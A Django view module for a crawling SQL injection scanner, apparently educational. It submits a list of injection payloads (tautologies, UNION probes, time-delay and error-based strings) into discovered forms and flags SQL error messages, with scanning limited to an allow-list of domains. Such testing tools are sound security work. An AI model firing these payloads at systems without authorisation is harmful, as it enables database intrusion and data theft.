from django.shortcuts import render
from django.conf import settings
from .forms import ScanForm
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
import requests

PAYLOADS = [
    "'", '"', 
    "' OR '1'='1", 
    '" OR "1"="1',
    "' OR '1'='1' --",
    '" OR "1"="1" --',
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' AND SLEEP(5)--",      # MySQL time-based
    "' AND '1'='1",
    "' AND '1'='2",
    "admin' --",
    "'; WAITFOR DELAY '0:0:5'--", # MSSQL time delay
    "') OR ('1'='1",
    "') OR ('1'='2",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    "'||(SELECT '')||'",
    "' AND 1=CAST((SELECT CURRENT_USER) AS INT)--"
]

SQL_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark after the character string",
    "quoted string not properly terminated",
    "sql syntax",
    "mysql_fetch",
    "syntax error",
    "sqlite error",
    "pg::syntaxerror"
]

def is_allowed_domain(url):
    try:
        host = urlparse(url).hostname
        return host in settings.ALLOWED_SCAN_DOMAINS
    except:
        return False

def get_forms(html, base_url):
    soup = BeautifulSoup(html, "html.parser")
    forms = []
    for form in soup.find_all("form"):
        action = form.attrs.get("action") or ""
        method = form.attrs.get("method", "get").lower()
        inputs = []
        for i in form.find_all(["input", "textarea", "select"]):
            typ = i.attrs.get("type", "text")
            name = i.attrs.get("name")
            value = i.attrs.get("value", "")
            inputs.append({"type": typ, "name": name, "value": value})
        forms.append({"action": urljoin(base_url, action), "method": method, "inputs": inputs})
    return forms

def build_payload_data(inputs, payload):
    data = {}
    for inp in inputs:
        if not inp["name"]:
            continue
        if inp["type"] != "submit":
            data[inp["name"]] = f"test{payload}"
    return data

def detect_vuln(text):
    if not text:
        return False
    tl = text.lower()
    return any(sig in tl for sig in SQL_ERRORS)

def scan_view(request):
    results = None
    if request.method == "POST":
        form = ScanForm(request.POST)
        if form.is_valid():
            url = form.cleaned_data["base_url"]
            crawl = form.cleaned_data["crawl"]
            max_pages = form.cleaned_data["max_pages"]

            if not is_allowed_domain(url):
                form.add_error("base_url", "This domain is not in the allowed scan list. Add it to ALLOWED_SCAN_DOMAINS in settings.py.")
            else:
                session = requests.Session()
                session.headers["User-Agent"] = "SafeEducationalScanner/1.0"

                pages_to_scan = [url]
                visited = set()
                scan_results = []

                while pages_to_scan and len(visited) < max_pages:
                    page_url = pages_to_scan.pop(0)
                    if page_url in visited:
                        continue
                    try:
                        resp = session.get(page_url, timeout=5)
                    except:
                        continue
                    visited.add(page_url)
                    forms = get_forms(resp.text, page_url)

                    for form_def in forms:
                        for payload in PAYLOADS:
                            data = build_payload_data(form_def["inputs"], payload)
                            try:
                                if form_def["method"] == "post":
                                    r = session.post(form_def["action"], data=data, timeout=5)
                                else:
                                    r = session.get(form_def["action"], params=data, timeout=5)
                                vuln = detect_vuln(r.text)
                            except:
                                vuln = False
                            scan_results.append({
                                "page": page_url,
                                "action": form_def["action"],
                                "method": form_def["method"].upper(),
                                "payload": payload,
                                "vulnerable": vuln
                            })

                    if crawl:
                        soup = BeautifulSoup(resp.text, "html.parser")
                        for a in soup.find_all("a", href=True):
                            link = urljoin(page_url, a["href"])
                            host = urlparse(link).hostname
                            if host in settings.ALLOWED_SCAN_DOMAINS and link not in visited and link not in pages_to_scan:
                                pages_to_scan.append(link)

                results = scan_results
    else:
        form = ScanForm()

    return render(request, "scanner/scan.html", {"form": form, "results": results})
